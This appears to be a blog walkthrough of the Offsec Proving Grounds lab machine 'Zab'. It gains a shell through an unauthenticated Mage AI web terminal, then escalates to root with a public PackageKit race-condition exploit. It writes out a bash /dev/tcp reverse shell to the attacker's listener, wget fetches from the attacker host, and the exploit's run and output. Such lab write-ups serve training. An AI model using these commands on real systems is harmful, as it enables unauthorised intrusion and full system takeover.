---
layout: post
title: "Offsec Proving Grounds - Zab Walkthrough"
subtitle: "Intermediate Difficulty"
date: 2026-06-21
author: "May Azcarraga"
categories: [security, penetration-testing]
tags: [offsec, proving-grounds, linux]
img: ":2026-06-21-zab/Pasted-image-20260621153716.png"
image_viewer_on: true
image_lazy_loader_on: true
---

# Zab — Proving Grounds

**IP:** 192.168.104.210
**OS:** Linux
**Stack:** Mage AI 0.9.75, Apache 2.4.52, PackageKit 1.2.5
**Vulnerability chain:** Mage AI unauthenticated terminal → www-data → CVE-2026-41651 PackageKit TOCTOU → root

---

## Overview

Zab is a Linux machine that pairs a web-accessible data pipeline tool with a locally-bound monitoring platform — a common enterprise pattern that creates a layered attack surface. I gained initial access through Mage AI's unauthenticated browser terminal, then used linpeas to surface a recently-published local privilege escalation in PackageKit that bypassed the intended path entirely. What makes this box interesting is that it rewards thorough enumeration over a fixed attack chain: the intended route involves Zabbix credential extraction, port forwarding, and sudo abuse, but a sharp-eyed look at service versions opens a shorter door.

---

## Reconnaissance

### 2.1 Port Scan

I started with my standard rustscan one-liner, exporting the target IP first to keep commands clean:

```bash
export ip=192.168.104.210
rustscan -a $ip --accessible -r 1-65535 --ulimit 5000 -- -A -sC -sV
```

The `--ulimit 5000` flag prevents file descriptor exhaustion during the fast connect phase, while `-A -sC -sV` passed through to Nmap handles aggressive OS detection, default scripts, and service/version probing. Three ports came back open:

| Port | Service | Banner / Notes |
|------|---------|----------------|
| 22/tcp | SSH | OpenSSH 8.9p1 Ubuntu |
| 80/tcp | HTTP | Apache 2.4.52 — Ubuntu default page |
| 6789/tcp | HTTP | Tornado 6.3.3 — Mage AI, version 0.9.75 |

Port 6789 running Tornado is immediately worth attention. Tornado is a Python web framework commonly used as the backend for Jupyter-style notebook applications — and Mage AI is exactly that kind of tool: a data pipeline IDE with a browser-based interface. Notebook/IDE applications frequently ship with embedded terminals as a convenience feature, and those terminals often run under the web server's service account with no authentication gate.

Port 80 showing only the Apache default page is also notable. A plain default page on a live lab box usually means the intended vhost or application path is accessible some other way — localhost only, a specific vhost header, or a subdirectory not linked from the index.

### 2.2 Web Enumeration

I ran feroxbuster against port 80 to look for hidden content:

```bash
feroxbuster -u http://$ip -C 403 404 405 503 -x php,txt,html,js -t 10 -r -q
```

The `-C` flag suppresses responses with those specific status codes, which dramatically reduces noise from misconfigured error pages. The `-r` flag follows redirects, and `-q` keeps output clean by suppressing the banner.

The interesting hit: `http://192.168.104.210/local.txt` — a 33-byte file readable without authentication, sitting in the Apache web root. Checking the filesystem permissions from the Mage terminal later confirmed it was owned by root but group-readable by `www-data`. Apache was running as `www-data`, so the file was served directly. That's the local flag, available before any exploitation.

Navigating to port 6789 confirmed the Mage AI dashboard. The version number — 0.9.75 — was displayed on the dashboard itself, which made version fingerprinting trivial.

![:img](:2026-06-21-zab/Pasted-image-20260621153716.png)

---

## Vulnerability Identification

**CVE-2024-8072 — Mage AI Terminal Server Information Leak / Unauthenticated Access**

The Mage AI web terminal at `http://192.168.104.210:6789/terminal` was accessible without any authentication challenge. This is consistent with CVE-2024-8072, documented by JFrog Security Research, which describes Mage AI's terminal server exposing sensitive server-side information and shell access to unauthenticated users. The root cause is architectural: Mage ships its pipeline IDE with a fully interactive terminal as a developer convenience feature, and versions prior to a certain threshold do not enforce session authentication on that endpoint. An attacker with network access to port 6789 gets a shell — no credentials required.

The terminal executed commands as `www-data` (uid=33), which is the standard Apache service account on Debian/Ubuntu systems. This is a low-privilege account with read access to the web root, but not much else — escalation would be required.

**CVE-2026-41651 — PackageKit TOCTOU Local Privilege Escalation (Pack2TheRoot)**

Linpeas flagged PackageKit version 1.2.5 as falling within the vulnerable range `>= 1.0.2, <= 1.3.4` for CVE-2026-41651. PackageKit is a system service that provides a D-Bus interface for installing packages, designed to allow unprivileged users to trigger package operations that ultimately run with root privileges. The vulnerability is a **Time-of-Check Time-of-Use (TOCTOU) race condition** in how PackageKit validates `.deb` package files during installation.

The mechanism: an attacker submits two D-Bus installation requests in rapid succession — a benign "dummy" package first, followed immediately by a malicious "payload" package. PackageKit checks the dummy package for safety during the first transaction, but due to a race window in the dispatch loop, the payload package can be slipped in and processed with root privileges before the validation for the second transaction completes. The exploit weaponizes this race to drop a SUID copy of bash at `/tmp/.suid_bash`, which can then be executed to gain an effective UID of 0.

These two vulnerabilities chain cleanly: the Mage terminal gives us a shell as `www-data`, and the PackageKit race condition elevates that shell to root without needing to pivot through any other user account.

---

## Exploitation

### Step 1 — Access the Mage AI Terminal

I navigated to `http://192.168.104.210:6789/terminal` in the browser. The terminal loaded immediately with no login prompt. Running `id` confirmed the execution context:

```
uid=33(www-data) gid=33(www-data) groups=33(www-data)
```

![:img](:2026-06-21-zab/Pasted-image-20260621155405.png)

This is significant because it confirms no authentication barrier exists between a network-accessible attacker and a live shell on the server. The terminal is not sandboxed or containerized — it runs directly on the host OS under the Apache service account.

I also confirmed the local flag directly from the terminal:

```
www-data@zab:~/html$ ls -al
-rw-r----- 1 root     www-data    33 Jun 21 22:02 local.txt

www-data@zab:~/html$ cat local.txt
ef573527f82eac9559d16710bcd3c0bc
```

The file is owned by root, group `www-data`, with `640` permissions — so `www-data` can read it, and Apache serves it to anyone who requests it over HTTP. This is the local.txt flag.

### Step 2 — Upgrade to a Reverse Shell

The Mage terminal is functional but inconvenient — pasting is blocked, and the UI is session-bound to the browser.

![:img](:2026-06-21-zab/Pasted-image-20260621155845.png) A proper reverse shell gives a more stable working environment for running tools. I set up a listener on my Kali machine first:

```bash
# On Kali (192.168.45.186)
penelope -l 1337
```

Then I typed the reverse shell payload manually into the Mage terminal:

```bash
/bin/bash -i >& /dev/tcp/192.168.45.186/1337 0>&1
```

This works because `/dev/tcp` is a bash built-in pseudo-device that opens a TCP socket. The `>&` redirects both stdout and stderr into that socket, and `0>&1` connects stdin back from the socket — creating a full bidirectional shell over TCP. Penelope caught the connection and gave me an upgraded interactive shell.

---

## Privilege Escalation

### 6.1 — Enumerate with Linpeas

I transferred linpeas to the target by hosting it over HTTP from my Kali machine and fetching it from the reverse shell:

```bash
# On Kali
python3 -m http.server 80

# On target
cd /tmp
wget http://192.168.45.186/linpeas.sh
chmod +x linpeas.sh
./linpeas.sh | tee linpeas.out
```

Linpeas surfaced a high-confidence finding in its "Linux Exploit Suggester" checks:

![:img](:2026-06-21-zab/Pasted-image-20260621160629.png)

```
╔══════════╣ Checking for PackageKit Pack2TheRoot (CVE-2026-41651) (T1068)
╚ https://github.security.telekom.com/2026/04/pack2theroot-linux-local-privilege-escalation.html
PackageKit version detected: 1.2.5
Vulnerable to CVE-2026-41651 (Pack2TheRoot) - PackageKit 1.2.5 is in the vulnerable range >=1.0.2 <=1.3.4
```

![:img](:2026-06-21-zab/Pasted-image-20260621161522.png)

This is exactly the kind of finding that rewards running a thorough enumeration script rather than jumping straight to known techniques. The installed PackageKit version fell squarely in the vulnerable range, and the linpeas check even linked directly to the Deutsche Telekom Security research post describing the vulnerability.

### 6.2 — Exploit CVE-2026-41651 (PackageKit TOCTOU)

The exploit works by racing two D-Bus package installation calls against each other. PackageKit processes the first (safe) package and then — due to the TOCTOU window in the transaction dispatcher — processes the malicious payload package with root privileges before re-validating. The payload package drops a SUID copy of bash into `/tmp/.suid_bash`. Once that file exists, any user can run `bash -p` against it to inherit root's effective UID.

I cloned the proof-of-concept and ran it directly from `/tmp`:

```bash
cd /tmp
git clone https://github.com/Vozec/CVE-2026-41651
cd CVE-2026-41651
make
chmod +x cve-2026-41651
./cve-2026-41651
```

The `make` step confirmed the binary was already pre-compiled in the repository (`make: Nothing to be done for 'all'.`), so no build toolchain was needed on the target.

![:img](:2026-06-21-zab/Pasted-image-20260621161733.png)

The exploit output showed the race completing successfully:

```
[*] Building packages (pure C)...
[+] dummy   : /tmp/.pk-dummy-71861.deb
[+] payload : /tmp/.pk-payload-71861.deb
[*] Transaction : /2_addeedda
[*] Step 1 : InstallFiles(SIMULATE=0x4, dummy) [async]
[*] Step 2 : InstallFiles(NONE=0x0, payload) [async]
[*] Waiting for dispatch (30 s max)...
[!] PK error 48: Failed to obtain authentication.
[*] Polling for payload (120 s max)...
[*] t+1s: payload=exists dpkg_lock=free suid=not yet
[*] t+2s: payload=exists dpkg_lock=free suid=not yet

[+] SUCCESS — SUID bash at t+1500ms
uid=33(www-data) gid=33(www-data) euid=0(root) groups=33(www-data)
```

Notice that `euid=0(root)` — the effective UID is root even though the real UID remains `www-data`. This is the hallmark of a SUID binary execution: the file system bit causes the kernel to set the process's effective UID to the file's owner (root) at exec time. The `PK error 48` for the dummy package is expected — PackageKit correctly rejected the dummy because it lacked a proper authentication token, but that rejection happens after the race window has already been exploited.

---

## Proof

```bash
hostname && whoami && cat /root/proof.txt && ip a
```

![:img](:2026-06-21-zab/Pasted-image-20260621162256.png)

```
zab
root
68132607888db2eb63c9091d7c38a8ba
1: lo: <LOOPBACK,UP,LOWER_UP> mtu 65536 qdisc noqueue state UNKNOWN group default qlen 1000
    link/loopback 00:00:00:00:00:00 brd 00:00:00:00:00:00
    inet 127.0.0.1/8 scope host lo
       valid_lft forever preferred_lft forever
3: ens192: <BROADCAST,MULTICAST,UP,LOWER_UP> mtu 1500 qdisc mq state UP group default qlen 1000
    link/ether 00:50:56:86:38:f5 brd ff:ff:ff:ff:ff:ff
    altname enp11s0
    inet 192.168.104.210/24 brd 192.168.104.255 scope global ens192
       valid_lft forever preferred_lft forever
```

---

## What I Learned

**What worked**

Running linpeas early and reading its output carefully paid off here. The PackageKit finding was presented clearly with version numbers, a vulnerable range, and a direct link to the research post — everything needed to act on it immediately. The exploit itself was clean and self-contained: pre-compiled binary, no build dependencies required on target, consistent success within a couple of seconds.

The Mage terminal as the initial foothold was also straightforward once I recognized what Tornado on port 6789 likely meant. The lesson: when you see a data science or pipeline tool exposed on a non-standard port, check for a browser terminal before reaching for a CVE.

**What I got stuck on**

The Mage terminal blocked paste, which made typing the reverse shell payload tedious. I had to type the `/dev/tcp` payload character by character. In hindsight, a shorter payload (e.g., using `curl | bash` to fetch a script) would have been smarter given the paste restriction.

**Key takeaway**

The intended path for this machine was substantially longer: extract MySQL credentials from `/etc/zabbix/web/zabbix.conf.php`, crack a bcrypt hash with hashcat, use chisel to forward the Zabbix UI from localhost, abuse Zabbix alert scripts for a shell as the `zabbix` user, then escalate via `sudo rsync`. That's five distinct steps across two applications, involving credential extraction, hash cracking, port forwarding, and a GTFOBins abuse.

The linpeas path collapsed all of that to a single exploit run. This is a reminder that enumeration tools exist precisely to surface information you wouldn't find by following a linear mental model. The intended path is the authored path — but the machine doesn't know you took a shortcut, and root is root.

---

## References

- JFrog Security Research. "Mage AI Terminal Server Information Leakage — JFSA-2024-001039574." *JFrog Security Research Blog*. <https://research.jfrog.com/vulnerabilities/mage-ai-terminal-server-infoleak-jfsa-2024-001039574/>
- NVD. "CVE-2024-8072 Detail." *National Vulnerability Database*. <https://nvd.nist.gov/vuln/detail/CVE-2024-8072>
- Deutsche Telekom Security. "Pack2TheRoot — Linux Local Privilege Escalation via PackageKit (CVE-2026-41651)." *Telekom Security GitHub*. <https://github.security.telekom.com/2026/04/pack2theroot-linux-local-privilege-escalation.html>
- Vozec. "CVE-2026-41651 Exploit PoC." *GitHub*. <https://github.com/Vozec/CVE-2026-41651>
- GTFOBins. "rsync." <https://gtfobins.github.io/gtfobins/rsync/> *(intended path reference)*
- CarlosPolop. "PEASS-ng / linpeas." *GitHub*. <https://github.com/carlospolop/PEASS-ng>
